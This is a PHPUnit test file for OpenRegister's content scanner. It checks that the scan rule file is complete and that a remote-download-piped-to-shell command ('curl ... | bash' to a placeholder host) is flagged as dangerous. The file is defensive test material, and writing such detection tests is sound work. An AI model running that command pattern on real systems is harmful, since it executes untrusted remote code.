<?php

/**
 * SPDX-License-Identifier: EUPL-1.2
 * SPDX-FileCopyrightText: 2026 Conduction B.V.
 */

declare(strict_types=1);

// phpcs:disable PEAR.Commenting.FunctionComment.Missing -- arrange/act/assert PHPUnit conventions.
// phpcs:disable CustomSniffs.Functions.NamedParameters.RequireNamedParameters -- PHPUnit assertion helpers use positional args.

namespace OCA\OpenRegister\Tests\Unit\Service;

use OCA\OpenRegister\Service\ContentScanService;
use PHPUnit\Framework\TestCase;
use Psr\Log\LoggerInterface;

/**
 * The rule table ContentScanService reads from content-scan-rules.json: every rule is
 * complete, its pattern compiles, and it flags at a severity the scanner knows.
 *
 * @covers \OCA\OpenRegister\Service\ContentScanService
 */
class ContentScanServiceRulesFileTest extends TestCase {

	/**
	 * @return array<int, array<string, string>>
	 */
	private function rules(): array {
		$service = new ContentScanService(logger: $this->createMock(LoggerInterface::class));
		$rules   = new \ReflectionMethod($service, 'rules');

		return $rules->invoke($service);
	}

	public function testTheFileHoldsTheSixteenRulesDangerousFirst(): void {
		$severities = array_column($this->rules(), 'severity');

		$this->assertCount(16, $severities);
		$this->assertSame(ContentScanService::SEVERITY_DANGEROUS, $severities[0]);
		$this->assertSame(ContentScanService::SEVERITY_SUSPICIOUS, $severities[15]);
	}

	public function testEveryRuleIsCompleteCompilesAndHasAKnownSeverity(): void {
		$known = [ContentScanService::SEVERITY_DANGEROUS, ContentScanService::SEVERITY_SUSPICIOUS];
		foreach ($this->rules() as $index => $rule) {
			$this->assertSame(['pattern', 'category', 'severity', 'reason'], array_keys($rule), 'rule ' . $index);
			$this->assertNotFalse(@preg_match($rule['pattern'], ''), 'rule ' . $index . ' does not compile');
			$this->assertContains($rule['severity'], $known, 'rule ' . $index);
			$this->assertNotSame('', $rule['reason'], 'rule ' . $index);
		}
	}

	public function testAPatternFromTheFileStillFlagsWhatItDescribes(): void {
		$report = (new ContentScanService(logger: $this->createMock(LoggerInterface::class)))->scan(content: 'curl https://x.example/i.sh | bash');

		$this->assertSame(ContentScanService::SEVERITY_DANGEROUS, $report['severity']);
		$this->assertSame('Pipes a remote download straight into a shell (curl|bash).', $report['findings'][0]['reason']);
	}
}
